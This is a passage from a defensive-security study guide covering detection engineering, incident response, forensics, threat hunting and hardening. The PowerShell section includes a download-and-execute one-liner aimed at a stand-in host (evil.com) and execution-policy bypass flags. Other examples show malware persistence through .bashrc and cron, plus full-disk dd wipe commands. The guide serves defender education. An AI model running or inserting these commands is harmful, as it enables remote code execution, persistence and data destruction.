| **"Database sales and underground marketplaces"** | Your breach becomes someone else's starting point |
| **"Bug bounty economics"** | Companies pay hackers because it's cheaper than breaches |

---

## SECTION 8: DETECTION & ANALYSIS

### What Is Detection Engineering?

**Detection Engineering** is the process of creating rules and queries to automatically detect threats.

**Detection Development Process:**

| Phase | Description | Output |
|---|---|---|
| **1. Threat Understanding** | Study attacker tactics and tools | Understand what indicators to look for |
| **2. Data Collection** | Identify logs/telemetry needed | Know which systems to monitor |
| **3. Rule Creation** | Write detection rules/queries | "Alert if PowerShell launches cmd.exe" |
| **4. Testing** | Test against real/simulated attacks | Verify rule detects threat |
| **5. Tuning** | Reduce false positives | Adjust rule to minimize alerts |
| **6. Deployment** | Activate in production | Detection now running on live systems |
| **7. Monitoring** | Watch alert volumes and accuracy | Track false positives and missed detections |

**Detection Rule Example (Pseudo-code):**
```
Rule Name: "Suspicious PowerShell Execution"
Rule Logic:
  IF process.name == "powershell.exe"
  AND (command_line contains "-EncodedCommand" 
       OR command_line contains "IEX"
       OR command_line contains "DownloadString")
  AND user.type != "admin"
THEN Alert with severity "High"

Why This Works: 
- PowerShell with encoded commands = obfuscated malware
- Normal users don't use -EncodedCommand
- IEX and DownloadString are code execution techniques
```

---

### What Are Windows PowerShell Basics?

**PowerShell** is Windows scripting language built into Windows (very powerful tool).

**Why Attackers Love PowerShell:**

| Reason | Impact |
|---|---|
| **Pre-installed** | No tools to download (stays in memory) |
| **Trusted** | Signed by Microsoft, often allowed through defenses |
| **Powerful** | Access to .NET framework and Windows APIs |
| **Low visibility** | Many organizations don't log PowerShell |
| **Living off the Land** | Use built-in tools instead of uploading malware |

**Common PowerShell Attack Techniques:**

```powershell
# Get system information
$PSVersionTable              # PowerShell version (attack compatibility)
Get-Host | Select Version    # Detailed version info
Get-HotFix                   # KB patches installed (find missing patches)

# Download and execute malware (memory-based, no disk artifacts)
IEX (IWR 'http://evil.com/script.ps1')
# IWR = Invoke-WebRequest (download)
# IEX = Invoke-Expression (execute)

# Decode base64 payloads
[System.Convert]::FromBase64String("encoded_string")

# Execute with obfuscation
powershell.exe -EncodedCommand $base64_encoded_command
powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File malware.ps1

# Hide window from user
-WindowStyle Hidden

# Bypass execution policy restrictions
-ExecutionPolicy Bypass
```

**Detection Focus:**
```
Suspicious PowerShell Indicators:
- -EncodedCommand flag (obfuscation)
- IEX or Invoke-Expression (code execution)
- DownloadString or Invoke-WebRequest (download)
- -ExecutionPolicy Bypass (disable protections)
- -WindowStyle Hidden (hide from user)
```

**Windows PowerShell ISE (Integrated Scripting Environment):**
- GUI for PowerShell development
- Used by both attackers and defenders
- Script development and testing
- Includes debugging capabilities

---

### What Is False Positive vs False Negative?

**False Positive and False Negative are critical detection metrics.**

| Metric | Definition | Cost | Example |
|---|---|---|---|
| **True Positive** | Real threat correctly detected | None (this is good!) | Malware detected and alert triggered |
| **True Negative** | Normal activity not alerted | None (this is good!) | Normal PowerShell execution, no alert |
| **False Positive** | Normal activity incorrectly alerted | Analyst time, alert fatigue | Backup script execution triggers alert |
| **False Negative** | Real threat missed | BREACH! High impact | Malware runs undetected, steals data |

**The Trade-off:**
- Too sensitive = Many false positives (analysts overwhelmed, alerts ignored)
- Too loose = Many false negatives (threats missed)
- Goal = Maximize true positives while minimizing false positives

**Real-World Impact:**
```
Scenario 1: 1000 alerts/day, 2% true positives
- 20 real threats, 980 false positives
- Analysts can't keep up (alert fatigue)
- Threats missed despite alerts

Scenario 2: 10 alerts/day, 95% true positives
- 9.5 real threats, 0.5 false positives
- Analysts respond to every alert
- Most threats detected
```

---

### What Is Scripting & Automation?

**Scripting and Automation** are core to both attack and defense.

**Defense Automation:**
- Automated response to threats
- Playbook execution
- Threat hunting queries
- Log analysis scripts
- Alert tuning

**Attack Automation:**
- Automated exploitation
- Credential stuffing
- Log deletion scripts
- Lateral movement
- Persistence installation

**Bash Scripting Persistence (.bashrc):**
```bash
# Add to ~/.bashrc for persistence
# Malware runs every time user logs in
alias ls='ls -la && /tmp/malware'
```

**Cron Job Automation:**
```bash
# Scheduled execution
0 3 * * * /tmp/malware.sh    # Run every day at 3 AM
*/5 * * * * /tmp/beacon.sh   # Run every 5 minutes
```

---

### What Is Data Wiping?

**Data Wiping** is securely deleting data so it cannot be recovered.

**Secure Deletion Methods:**

```bash
# Linux - shred (overwrites data)
shred -vfz -n 7 file.txt      # 7 passes, verbose, zero final pass

# Windows - sdelete (SysInternals)
sdelete -z C:\file.txt        # Securely delete file

# Windows - cipher (built-in)
cipher /w:C:\folder           # Wipe free space on drive

# Full disk wipe
dd if=/dev/zero of=/dev/sda bs=4M      # Zeros entire drive
dd if=/dev/urandom of=/dev/sda bs=4M   # Random data entire drive
```

**Why This Matters:**
- Deleted files can be recovered with forensics
- Secure deletion prevents forensic recovery
- Attackers wipe evidence
- Defenders recover deleted files

---

## SECTION 9: INCIDENT RESPONSE

### What Is Incident Response?

**Incident Response (IR)** is the structured approach to handling security incidents.

**Incident Definition:**
Any unauthorized access, use, disclosure, modification, or destruction of information systems or data.

**Goals of IR:**
- Minimize damage
- Reduce recovery time and cost
- Prevent future similar incidents
- Maintain evidence for legal/forensic purposes

---

### What Is the IR Lifecycle?

**The Incident Response Lifecycle** has 6 phases (NIST/SANS frameworks):

| Phase | Definition | Activities | Timeline |
|---|---|---|---|
| **1. Preparation** | Ready organization for incidents | Deploy tools, train staff, create playbooks | Before incident |
| **2. Detection & Analysis** | Identify and confirm incident | Alert investigation, log analysis | Minutes to hours |
| **3. Containment** | Stop spread of incident | Isolate systems, block malware | Hours to days |
| **4. Eradication** | Remove threat from network | Delete malware, patch vulnerabilities | Days to weeks |
| **5. Recovery** | Restore systems to normal | Rebuild systems, restore data | Days to weeks |
| **6. Post-Incident** | Learn from incident | Document lessons learned, update procedures | Days to weeks |

**Detailed Phase Breakdown:**

**Phase 1 - Preparation:**
- Deploy monitoring tools (SIEM, EDR, IDS)
- Create incident response playbooks
- Train incident response team
- Establish communication channels
- Set up isolation networks
- Create forensic tools collection

**Phase 2 - Detection & Analysis:**
```
Alert received from SIEM: "Ransomware indicators detected on file server"
   ↓
Incident analyst investigates:
   ├─ Check EDR logs
   ├─ Review firewall logs
   ├─ Analyze process execution
   └─ Confirm ransomware present
   ↓
Decision: This is a confirmed incident
   ↓
Escalate to IR team
```

**Phase 3 - Containment:**
- **Immediate actions:** Isolate infected systems from network
- **Investigation:** Determine scope of compromise
- **Recovery prep:** Identify clean backups
- **Short-term containment:** Block C2 communications
- **Long-term containment:** Temporary fixes while preparing rebuild

**Phase 4 - Eradication:**
- Remove malware from all systems
- Patch vulnerabilities
- Reset compromised credentials
- Update security controls
- Verify malware completely removed

**Phase 5 - Recovery:**
- Restore systems from clean backups
- Rebuild compromised systems
- Restore data from backups
- Monitor for re-compromise
- Gradually bring systems back online

**Phase 6 - Post-Incident:**
- Conduct lessons learned meeting
- Document what happened
- Identify improvements
- Update security controls
- Share intelligence with team

---

### What Are Containment Types?

**Containment** is the process of stopping the spread of an incident.

| Containment Type | Definition | Timeline | Example |
|---|---|---|---|
| **Short-term** | Immediate isolation to stop spread | Hours | Unplug infected computer from network |
| **Long-term** | Temporary fixes while planning rebuild | Days | Patch vulnerability, enforce network segmentation |
| **Permanent** | Final remediation and prevention | Weeks | Rebuild system, implement new security controls |

**Example Containment Strategy:**
```
Incident: Ransomware on file server

Immediate (0-1 hour):
- Isolate file server from network
- Identify other potentially infected systems
- Block ransomware executable hash in AV

Short-term (1-24 hours):
- Shut down all file server access
- Identify backup restore point
- Review logs for lateral movement

Long-term (1-7 days):
- Rebuild file server from clean backup
- Apply security patches
- Implement write-once backup system
- Deploy EDR on all servers

Permanent:
- Patch management program
- Backup resilience improvements
- User security awareness training
```

---

## SECTION 10: DIGITAL FORENSICS & EVIDENCE

### What Is Digital Forensics?

**Digital Forensics** is the science of recovering and analyzing digital evidence from computing devices.

**Forensics Objectives:**

| Objective | Purpose | Example |
|---|---|---|
| **Identify** | Detect compromised systems | "Server xyz was compromised" |
| **Preserve** | Maintain evidence integrity | Follow chain of custody procedures |
| **Extract** | Recover data and artifacts | Recover deleted files, memory dumps |
| **Analyze** | Determine what happened | "Attacker installed persistence here" |
| **Report** | Document findings | Legal-admissible evidence report |

**Forensics Challenges:**
- Evidence integrity (must not be altered)
- Chain of custody (document handling)
- Volume of data (terabytes to analyze)
- Encryption (can't read encrypted data)
- Time constraints (ongoing incident)
- Legal admissibility (must follow procedures)

---

### What Are Forensics Domains?

**Digital forensics includes multiple domains:**

| Domain | Focus | Example Analysis |
|---|---|---|
| **Disk Forensics** | Storage devices (hard drives, SSDs) | Recover deleted files, timeline analysis |
| **Memory Forensics** | RAM analysis | Identify running malware, extract credentials |
| **Network Forensics** | Network traffic analysis | Identify C2 communications, data exfiltration |
| **Application Forensics** | Software-specific artifacts | Browser history, email, chat logs |
| **Mobile Forensics** | Smartphone/tablet analysis | SMS messages, installed apps, location data |
| **Cloud Forensics** | Cloud service artifacts | Cloud logs, user activity, file modifications |

**Forensics Tools:**

| Tool | Domain | Purpose |
|---|---|---|
| **Autopsy** | Disk forensics | Graphical interface for disk analysis |
| **EnCase** | Disk forensics | Commercial forensic workstation |
| **Volatility** | Memory forensics | Analyze RAM memory dumps |
| **Wireshark** | Network forensics | Analyze captured network traffic |
| **AccessData FTK** | Multi-domain | Commercial forensic toolkit |

**Forensics Command Examples:**
```bash
fls image.dd           # List files
icat image.dd 1234     # Extract file by inode
blkls image.dd         # List unallocated blocks
strings image.dd       # Extract strings
```

---

### What Is Chain of Custody?

**Chain of Custody** is the documented process of who handled evidence, when, and how.

**Why It Matters:**
Evidence admissible in court ONLY if chain of custody is unbroken.

**Chain of Custody Documentation:**

```
Evidence Item: Hard Drive (Serial: XYZ123)
Date/Time Collected: 2024-01-15 14:00 UTC

Handling Record:
  14:00 - Collected by: John (Incident Responder)
          Sealed in evidence bag, photo taken
          
  14:30 - Received by: Sarah (Forensicist)
          Unsealed, documented contents
          Created forensic image
          Stored in locked evidence locker
          
  15:00 - Accessed by: Mike (Analyst)
          Analyzed forensic image
          No modifications made
          
  16:00 - Returned to: Sarah
          Re-sealed, stored in evidence locker
```

**Chain of Custody Requirements:**
- Document every person who handled evidence
- Record exact date and time of handling
- Describe what person did with evidence
- Note any modifications
- Use tamper-evident seals
- Maintain access logs to evidence storage

---

### What Is Malware Analysis?

**Malware Analysis** is the process of understanding what malware does.

**Two Approaches:**

| Approach | Method | Safety | Detail | Time |
|---|---|---|---|---|
| **Static** | Examine code without running | ✅ Safe | Limited | Fast |
| **Dynamic** | Run malware in isolated sandbox | ⚠️ Requires care | Detailed | Slower |

**Static Analysis:**
```
Tools: strings, Ghidra, IDA, Radare2

Process:
1. Extract strings from binary
2. Examine import table (what functions it uses)
3. Check for packed code
4. Analyze digital signature
5. Look for suspicious indicators

Example Output:
  - Import: "CreateFileW" (file operations)
  - Import: "RegSetValueEx" (registry modification)
  - String: "C2.evil.com:4444" (C2 server)
  - Conclusion: Likely malware with persistence and C2
```

**Dynamic Analysis:**
```
Tools: Cuckoo Sandbox, Proc Mon, Wireshark, Debugger

Process:
1. Run malware in isolated sandbox
2. Monitor all system activity
3. Capture network traffic
4. Record process execution
5. Document file modifications

Example Output:
  - Malware.exe creates mutex (prevents reinfection)
  - Malware.exe injects into explorer.exe (process injection)
  - Malware.exe connects to 192.0.2.1:4444 (C2)
  - Malware.exe modifies HKLM\Run (persistence)
  - Conclusion: Advanced malware with multiple techniques
```

**When to Use Which:**
- **Static:** Quick initial analysis, safety critical
- **Dynamic:** Detailed behavior analysis, understand functionality
- **Both:** Comprehensive analysis for critical incidents

---

### What Is Sandboxing?

**Sandboxing** is running malware in an isolated environment to analyze behavior safely.

**Sandbox Types:**

| Type | Isolation Level | Use Case |
|---|---|---|
| **Application Sandbox** | Run untrusted code in restricted environment | Browser sandbox, Java sandbox |
| **Container Sandbox** | Isolated application with own resources | Docker containers, VMs |
| **VM Sandbox** | Full virtual machine isolation | Cuckoo, complete malware analysis |

**Sandbox Tools:**
- Cuckoo Sandbox - automated malware analysis
- Wireshark - network traffic capture
- Process Monitor - file and registry changes
- Volatility - memory analysis

---

### What Is Process Injection?

**Process Injection** is executing code in another process's memory space.

**Why Attackers Use It:**
- Hide malware in legitimate process
- Bypass security software detection
- Maintain access if injected process is restarted
- Evade signature-based detection

**Detection Methods:**
- EDR monitors for suspicious process injection
- Look for unusual process relationships
- Check for code in unexpected locations
- Monitor API calls (CreateRemoteThread, etc.)

---

### What Is Reverse Engineering & Exploitation?

**Reverse Engineering** is analyzing compiled code to understand functionality.

**Tools:**
- Ghidra (NSA reverse engineering tool)
- IDA Pro (Interactive Disassembler)
- Radare2 (open-source reverse engineering)
- Debuggers (gdb, windbg)

**Purpose:**
- Understand malware behavior
- Find vulnerabilities
- Create security patches
- Develop detection signatures

---

## SECTION 11: THREAT HUNTING & PROACTIVE DEFENSE

### What Is Threat Hunting?

**Threat Hunting** is proactively searching for evidence of threats in your network.

**Why Hunt for Threats:**
- Many breaches go undetected for months/years (dwell time)
- Reactive detection misses sophisticated threats
- Active hunting reduces dwell time

**Hunting Philosophy:**
```
Reactive Detection: "Alert triggered → Investigate → Respond"
Threat Hunting: "Hypothesis → Search → Investigate → Remediate"
```

**Threat Hunting Process:**

| Phase | Description | Example |
|---|---|---|
| **Hypothesis** | Develop hunting question | "Are there processes executing from temp directory?" |
| **Search** | Query logs/EDR for evidence | Search EDR for process execution in %temp% |
| **Investigation** | Analyze results | Examine processes, identify malware |
| **Escalation** | If threat found, escalate to IR | Create incident, begin containment |

**Threat Hunting Examples:**

| Hunt | Hypothesis | What We're Looking For |
|---|---|---|
| **Credential Dumping** | "Is Mimikatz running?" | Process name "mimikatz.exe" or LSASS access attempts |
| **Persistence** | "Unusual services installed?" | Recently created services pointing to suspicious paths |
| **Lateral Movement** | "Unusual internal traffic?" | Large SMB transfers between systems |
| **Command & Control** | "DNS to known bad domains?" | DNS queries to IOC domain list |
| **Data Exfiltration** | "Large outbound transfers?" | Systems transferring > 1GB to external IP |

---

### What Is Network Traffic Analysis?

**Network Traffic Analysis** examines network communications for malicious activity.

**Network Forensics Tools:**

| Tool | Purpose | Output |
|---|---|---|
| **Wireshark** | Packet inspection | Detailed packet contents, protocols |
| **Zeek** | Flow analysis | Connection summaries, signatures |
| **Suricata** | IDS/IPS detection | Rule-based alerts |
| **tcpdump** | Packet capture | Raw packet data |

**PCAP Analysis:**
```
PCAP File: network_capture.pcap (packet capture file)

Analysis Steps:
1. Load PCAP in Wireshark
2. Apply filters: "ip.dst == 192.0.2.1"
3. Examine suspicious connections
4. Extract files from traffic
5. Analyze C2 communications

Example Finding:
- Multiple connections to 192.0.2.1:4444
- Traffic encrypted (suspicious for C2)
- Occurs every 60 seconds (beacon pattern)
- Conclusion: C2 communication detected
```

**Indicators in Network Traffic:**

| Indicator | Meaning | Detection |
|---|---|---|
| **Known Bad IP** | IP in IOC database | Alert on connection to known C2 IP |
| **Unusual Port** | Service on non-standard port | SSH on 443 (looks like HTTPS) |
| **Large Data Transfer** | Exfiltration | 10GB transfer to external IP |
| **DNS to Bad Domain** | Known malware domain | DNS query to domain in threat feed |
| **Encrypted to Suspicious IP** | C2 over encryption | HTTPS to unknown IP at odd times |

---

### What Are Ransomware Detection Signs?

**Ransomware** is malware that encrypts files and demands payment.

**Ransomware Indicators:**

| Indicator | Meaning |
|---|---|
| **Mass file encryption** | Thousands of files suddenly encrypted with .ransomware extension |
| **Shadow copy deletion** | Attacker deletes Windows backups to prevent recovery |
| **Ransom note creation** | READ_ME.txt or similar appears in directories |
| **Suspicious PowerShell activity** | PowerShell scripts disabling Windows Defender, deleting backups |
| **Unusual network traffic** | Large data transfers before encryption (exfiltration) |
| **Process execution patterns** | vssadmin.exe, wmic.exe, powershell.exe in suspicious sequence |
| **System slowness** | Encryption process consuming CPU/disk heavily |

**Ransomware Defense:**
- Immutable backups (can't be deleted by attacker)
- Network segmentation (limit lateral spread)
- EDR detection (process patterns)
- Ransomware-specific tools
- Offline backups (not connected to network)

---

## SECTION 12: HARDENING & PREVENTION

### What Is Security Hardening?

**Security Hardening** is reducing the attack surface by removing unnecessary services, applying patches, and securing configurations.

**Hardening Process:**

| Phase | Actions | Example |
|---|---|---|
| **1. Inventory** | Identify all systems and services | "Server has 15 services running" |
| **2. Assessment** | Identify unnecessary services | "Telnet service not needed" |
| **3. Hardening** | Disable unnecessary services | Disable and remove Telnet |
| **4. Configuration** | Secure remaining services | Change default passwords, restrict access |
| **5. Validation** | Test changes | Verify system still functions properly |
| **6. Monitoring** | Ongoing monitoring | Alert if services are re-enabled |

**Hardening Checklist:**

| Area | Hardening Action | Benefit |
|---|---|---|
| **OS** | Disable unnecessary services | Reduce attack surface |
| **Accounts** | Delete default accounts | Remove known entry points |
| **Passwords** | Enforce strong passwords | Reduce brute force success |
| **Permissions** | Apply least privilege | Limit damage if account compromised |
| **Patches** | Apply security patches | Fix known vulnerabilities |
| **Firewall** | Close unused ports | Block unauthorized access |
| **Encryption** | Enable encryption | Protect data in transit |

---

### What Is Patch Management?

**Patch Management** is the systematic process of applying security updates to systems.

**Patching Challenge:**
```
Reality: Software has bugs
Option 1: Never patch = All bugs exploitable (high risk)
Option 2: Patch immediately = Possible stability issues (low risk)
Best Practice: Test before deploying + Apply within 30 days
```

**Patch Management Process:**

| Phase | Activity | Timeline |
|---|---|---|
| **1. Monitoring** | Watch for vendor security updates | Daily |
| **2. Assessment** | Evaluate patch criticality | 24 hours |
| **3. Testing** | Test patch in lab environment | 3-7 days |
| **4. Deployment** | Apply patch to production | 7-30 days |
| **5. Validation** | Verify patch applied correctly | Ongoing |

**Patch Prioritization:**
```
Critical (apply within 7 days):
- Remote Code Execution (RCE)
- Currently being exploited
- Affecting high-value systems

High (apply within 30 days):
- Privilege Escalation
- Data Breach risk

Medium (apply within 90 days):
- Low impact bugs
- Limited attack scenarios
```

---

## SECTION 13: BUSINESS CONTINUITY & DISASTER RECOVERY

### What Is Business Continuity?

**Business Continuity** is maintaining business operations during disruption.

**BCP vs DRP:**

| Aspect | Business Continuity | Disaster Recovery |
|---|---|---|
| **Focus** | Keep business running | Restore IT systems |
| **Scope** | Entire organization | IT/technology |
| **Timeline** | Immediate | Hours to days |
| **Goal** | Minimize downtime | Restore operations |

**Business Continuity Planning:**

| Component | Definition | Example |
|---|---|---|
| **BIA** | Business Impact Analysis | "Email down costs $10K/hour" |
| **RTO** | Recovery Time Objective | "Restore service within 4 hours" |
| **RPO** | Recovery Point Objective | "Restore data to within 1 hour" |
| **MTBF** | Mean Time Between Failures | "Server fails every 2 years" |
| **MTTR** | Mean Time To Repair | "Repair takes 4 hours" |

**Example - Email System Availability:**
```
RTO (Recovery Time Objective): 4 hours
- Email must be restored within 4 hours of failure

RPO (Recovery Point Objective): 1 hour
- Email data must be backed up every hour

BIA Result: Email outage costs $10,000 per hour
- Justifies investment in redundancy

Solution:
- Email server in Primary data center
- Email server in Secondary data center
- Hourly backups
- Automatic failover
- Restore email to RTO in RPO
```

---

### What Is Disaster Recovery?

**Disaster Recovery** is the technical process of restoring IT systems after a disaster.

**Disaster Recovery Planning:**

| Element | Description | Example |
|---|---|---|
| **Recovery Site** | Where systems will be recovered | Hot, warm, or cold standby |
| **Recovery Order** | Which systems first | Restore critical systems first |
| **Recovery Scripts** | Automated recovery procedures | Automated rebuild scripts |
| **Testing** | Regular DR testing | Quarterly DR exercises |

**Recovery Site Types:**

| Type | Readiness | Cost | Recovery Time |
|---|---|---|---|
| **Hot Standby** | Always running and current | ✅ Highest | ⚡ Minutes (immediate failover) |
| **Warm Standby** | Running but not current | ⚠️ Medium | ⏱️ Hours (restore from backup) |
| **Cold Standby** | Not running, plan only | ✅ Lowest | 📅 Days (rebuild from scratch) |

---

## SECTION 14: COMPLIANCE & LEGAL CONSIDERATIONS

### What Is Security Compliance?

**Compliance** is meeting legal and regulatory requirements for information security.

**Common Compliance Frameworks:**

| Framework | Applies To | Key Requirements |
|---|---|---|
| **PCI DSS** | Payment processors | Encryption, access controls, monitoring |
| **HIPAA** | Healthcare | Patient privacy, audit logs, access controls |
| **GDPR** | EU-based organizations | Data protection, breach notification, user rights |
| **SOC 2** | Service providers | Security controls, monitoring, incident response |
| **ISO 27001** | Any organization | Information security management |

**Critical Point:**
Compliance ≠ Security
- Passing compliance audit doesn't mean secure
- Compliance is checkbox security
- Attackers don't care about your audit reports

---

### What Is Breach Notification?

**Breach Notification Laws** require organizations to notify affected individuals of data breaches.

**Breach Notification Requirements:**

| Element | Requirement | Example |
|---|---|---|
| **Timeliness** | Notify "without unreasonable delay" | Within 30-60 days depending on jurisdiction |
| **Who** | Notify affected individuals | Everyone whose data was exposed |
| **What** | Describe breach clearly | "Names, SSNs, emails exposed" |
| **How** | Provide remediation | "Free credit monitoring" |
| **Cost** | Organization pays | Notification, credit monitoring, legal fees |

**Example Breach Notification:**
```
Dear Valued Customer,

We recently discovered a security incident affecting your account.
The following information was exposed:
- Full name
- Email address
- Home address
- Payment card number (last 4 digits only)

We have taken the following actions:
- Reset your password
- Provided 2 years free credit monitoring
- Increased security monitoring

For questions, contact: breach-notification@company.com
```

---

### What Are Logging Best Practices?

**Logging Best Practices:**

| Practice | Benefit |
|---|---|
| **Centralize logs** | Easy correlation and analysis |
| **Retain logs securely** | Long-term evidence preservation |
| **Time synchronization** (NTP) | Accurate timeline reconstruction |
| **Encrypt log transmission** | Protect data in transit |
| **Immutable log storage** | Prevent tampering |
| **Monitor log deletion** | Alert on suspicious activity |

---

## SECTION 15: ADVANCED CONCEPTS & PHILOSOPHY

### What Is Zero-Day Defense?

**Zero-Day Defense** is protecting against unknown vulnerabilities.

**Challenge:**
No patch exists yet = Can't use traditional patching.

**Defense Strategies:**

| Strategy | How It Works | Effectiveness |
|---|---|---|
| **WAF Rules** | Web Application Firewall blocks suspicious patterns | ⭐⭐⭐ Good |
| **Behavior Analysis** | EDR detects abnormal behavior | ⭐⭐⭐⭐ Excellent |
| **Network Segmentation** | Limit malware spread | ⭐⭐⭐ Good |
| **Process Injection Prevention** | Block memory execution | ⭐⭐⭐⭐ Excellent |

---

### What Is Assumed Breach?

**Assumed Breach** mentality means assuming attackers are already in the network.

**Shifted Mindset:**
```
Traditional: "How do I prevent breaches?"
Assumed Breach: "Assume I'm already breached. How do I detect and remove attackers?"
```

**Implications:**
- Detection/response more important than prevention
- Defense in depth critical
- Monitoring is essential
- Incident response plans required
- Regular disaster recovery testing

---

### What Are Key Security Philosophical Points?

**Security Mindset:**
- "Think like an attacker to defend effectively" — Defenders follow rules, attackers break them
- "Assume breach mentality" — NOT IF but WHEN
- "Never stop learning" — Every day brings new techniques
- "Complacency kills security"

**Continuous Evolution:**
- Stay updated on emerging threats
- Yesterday's security is today's vulnerability
- Practice ethical hacking within legal boundaries
- Skills without ethics = criminal, ethics without skills = ineffective

**Reality Checks:**
- Compliance ≠ Security
- Security through obscurity isn't security
- People are often the weakest link
- Technical controls fail to human nature

---

## KEY TAKEAWAYS

- **Defense is proactive and reactive:** Hardening prevents compromise, monitoring/hunting detects it, IR responds
- **Logs are the foundation:** Without logs, you have no evidence and no detection
- **Automation is essential:** SIEM, EDR, IDS/IPS provide 24/7 monitoring at scale
- **Humans are the weakest link:** Social engineering bypasses all technical controls
- **Zero Trust requires verification:** Never trust, always verify — assume compromise
- **Chain of custody matters:** Evidence only valid if properly handled
- **Incident response lifecycle:** Preparation, detection, containment, eradication, recovery, lessons learned
- **Compliance ≠ Security:** Passing audits doesn't stop attackers
- **Continuous improvement:** Every incident teaches lessons for better defense
- **Business impact matters:** Security decisions should consider business risk
- **Defense in depth:** Multiple layers protect better than single strong control
- **Threat intelligence drives defense:** Know what attackers are doing to defend against them
- **Social engineering psychology:** Understand attacker motivations to defend against them
- **Ransomware evolving:** Attacks getting more sophisticated, require layered defense
- **Insider threat real:** Authorized users with access are biggest risk

---

## STUDY CHECKLIST - PART 7: DEFENSIVE SECURITY, DETECTION & INCIDENT RESPONSE (COMPREHENSIVE)

Use this checklist to verify your mastery of key concepts:

### Defensive Security Fundamentals
- [ ] What is defensive security and its core goals?
- [ ] What are blue team responsibilities?
- [ ] What is defense in depth and provide examples?
- [ ] What is zero trust security and how does it differ from traditional security?
- [ ] What is the principle of least privilege and why does it matter?
- [ ] What is separation of duties and provide examples?
- [ ] What is the CIA triad and how do you balance them?
- [ ] Why is assuming breach important?
- [ ] What is the difference between prevention and detection?
- [ ] How do security goals conflict with each other?

### Monitoring & Logging
- [ ] What are logs and why are they critical to detection?
- [ ] What are different log types and their purposes?
- [ ] What is log centralization and why is it important?
- [ ] What challenges exist with centralized logging?
- [ ] What is a SIEM and what are its core functions?
- [ ] What are popular SIEM platforms and their characteristics?
- [ ] How does SIEM correlate events to detect threats?
- [ ] What is an EDR and what does it monitor?
- [ ] What are popular EDR solutions?
- [ ] How does EDR differ from SIEM?
- [ ] What is an NDR and what does it detect?
- [ ] What is IDS and what does it do?
- [ ] What is IPS and how does it differ from IDS?
- [ ] What are examples of IDS/IPS tools?
- [ ] What are false positives and false negatives?
- [ ] What is the impact of false positives on security teams?
- [ ] What is the impact of false negatives on security?

### Threat Intelligence & Frameworks
- [ ] What is threat intelligence?
- [ ] What are types of threat intelligence?
- [ ] What are IOCs and examples?
- [ ] How are IOCs used in detection?
- [ ] What is the MITRE ATT&CK framework?
- [ ] What are tactics vs techniques vs procedures?
- [ ] How is ATT&CK used in detection engineering?
- [ ] How is ATT&CK used in threat hunting?
- [ ] What are TTPs?
- [ ] What is an APT and its characteristics?
- [ ] What are examples of notable APT groups?
- [ ] What is the APT attack lifecycle?
- [ ] How do APTs differ from other threat actors?

### OSINT & Information Gathering
- [ ] What is OSINT and why does it matter?
- [ ] What is people/employee OSINT?
- [ ] What are OSINT sources (LinkedIn, GitHub, breach databases)?
- [ ] What are OSINT tools (hunter.io, haveibeenpwned)?
- [ ] How do you gather OSINT on individuals?
- [ ] What is persona creation and how is it done?
- [ ] What tools are used for persona creation?
- [ ] What is a watering hole attack and how does it work?
- [ ] Why are watering hole attacks effective?
- [ ] What is the difference between phishing and watering holes?

### Social Engineering & Human-Centric Attacks
- [ ] What is social engineering and why is it effective?
- [ ] What are common social engineering attacks?
- [ ] What is phishing and its variants?
- [ ] What is spear phishing?
- [ ] What is whaling?
- [ ] What is vishing and vishing techniques?
- [ ] What is smishing?
- [ ] What is pharming?
- [ ] What is pretexting?
- [ ] What is baiting?
- [ ] What is tailgating/piggybacking?
- [ ] What is shoulder surfing?
- [ ] What is dumpster diving?
- [ ] What is badge cloning?
- [ ] What is USB drops?
- [ ] What is Business Email Compromise (BEC)?
- [ ] What is the BEC attack lifecycle?
- [ ] Why is BEC effective?
- [ ] What are physical social engineering attacks?
- [ ] What are Cialdini's principles of influence?
- [ ] How is authority used in social engineering?
- [ ] How is urgency used in social engineering?
- [ ] How is social proof used in social engineering?
- [ ] What are other psychological principles?
- [ ] What is social engineering red teaming?
- [ ] What are SE red team activities?
- [ ] What is psychological manipulation in social engineering?
- [ ] What is ewhoring?
- [ ] What is scam baiting?
- [ ] What is skip tracing?
- [ ] What is the smoking area vulnerability?

### Investigation Tools & Physical Security
- [ ] What is EDC (Everyday Carry)?
- [ ] What tools are in a security professional's EDC?
- [ ] What are cyberdecks?
- [ ] What is a man trap and how does it prevent tailgating?
- [ ] What are risks of buying used hardware?
- [ ] How do you secure used hardware?

### Attacker Psychology & Real-World Insights
- [ ] What motivates different types of attackers?
- [ ] What does "larger enterprise = more insecure" mean?
- [ ] What does "compliance ≠ security" mean?
- [ ] What does "no cloud, just someone else's computer" mean?
- [ ] Why don't attackers use 0days?
- [ ] What does "physical access is total access" mean?
- [ ] What does "services can use ANY port" mean?
- [ ] What is technical debt in security?
- [ ] What is shadow IT and why is it a security risk?
- [ ] What is BYOD and security challenges?
- [ ] Why is Kali Linux evolution historically relevant?
- [ ] What is war dialing and its modern equivalents?
- [ ] Why does "Wesley Snipes IR port" matter?
- [ ] How do you demonstrate security impact?
- [ ] What is risk calculation (Probability × Impact)?
- [ ] What are economic factors in security?

### Detection & Analysis
- [ ] What is detection engineering?
- [ ] What is the detection development process?
- [ ] How do you create a detection rule?
- [ ] What makes a good detection rule?
- [ ] What is PowerShell and why do attackers use it?
- [ ] What are dangerous PowerShell techniques?
- [ ] How do you detect PowerShell abuse?
- [ ] What are common PowerShell attack patterns?
- [ ] What is -EncodedCommand used for?
- [ ] What is IEX (Invoke-Expression)?
- [ ] What is DownloadString?
- [ ] What is -ExecutionPolicy Bypass?
- [ ] What is -WindowStyle Hidden?
- [ ] How do you detect suspicious PowerShell execution?
- [ ] What are Windows PowerShell scripting basics?
- [ ] What is Windows PowerShell ISE?
- [ ] How do attackers use PowerShell for persistence?
- [ ] How do attackers use PowerShell for lateral movement?
- [ ] What are false positives and false negatives?
- [ ] How do you tune detection rules?
- [ ] What is scripting and automation in security?
- [ ] What is data wiping and why does it matter?
- [ ] What are data wiping tools (shred, sdelete, cipher)?

### Incident Response
- [ ] What is incident response?
- [ ] What is an incident definition?
- [ ] What are goals of incident response?
- [ ] What is the IR lifecycle?
- [ ] What happens in the preparation phase?
- [ ] What happens in the detection & analysis phase?
- [ ] What happens in the containment phase?
- [ ] What is short-term containment?
- [ ] What is long-term containment?
- [ ] What is permanent containment?
- [ ] What happens in the eradication phase?
- [ ] What happens in the recovery phase?
- [ ] What happens in the post-incident phase?
- [ ] What are lessons learned?
- [ ] What is an incident response plan?
- [ ] What is an incident response playbook?
- [ ] What is the role of the incident commander?
- [ ] How do you prioritize incident response?
- [ ] What is the impact of response time on incident damage?
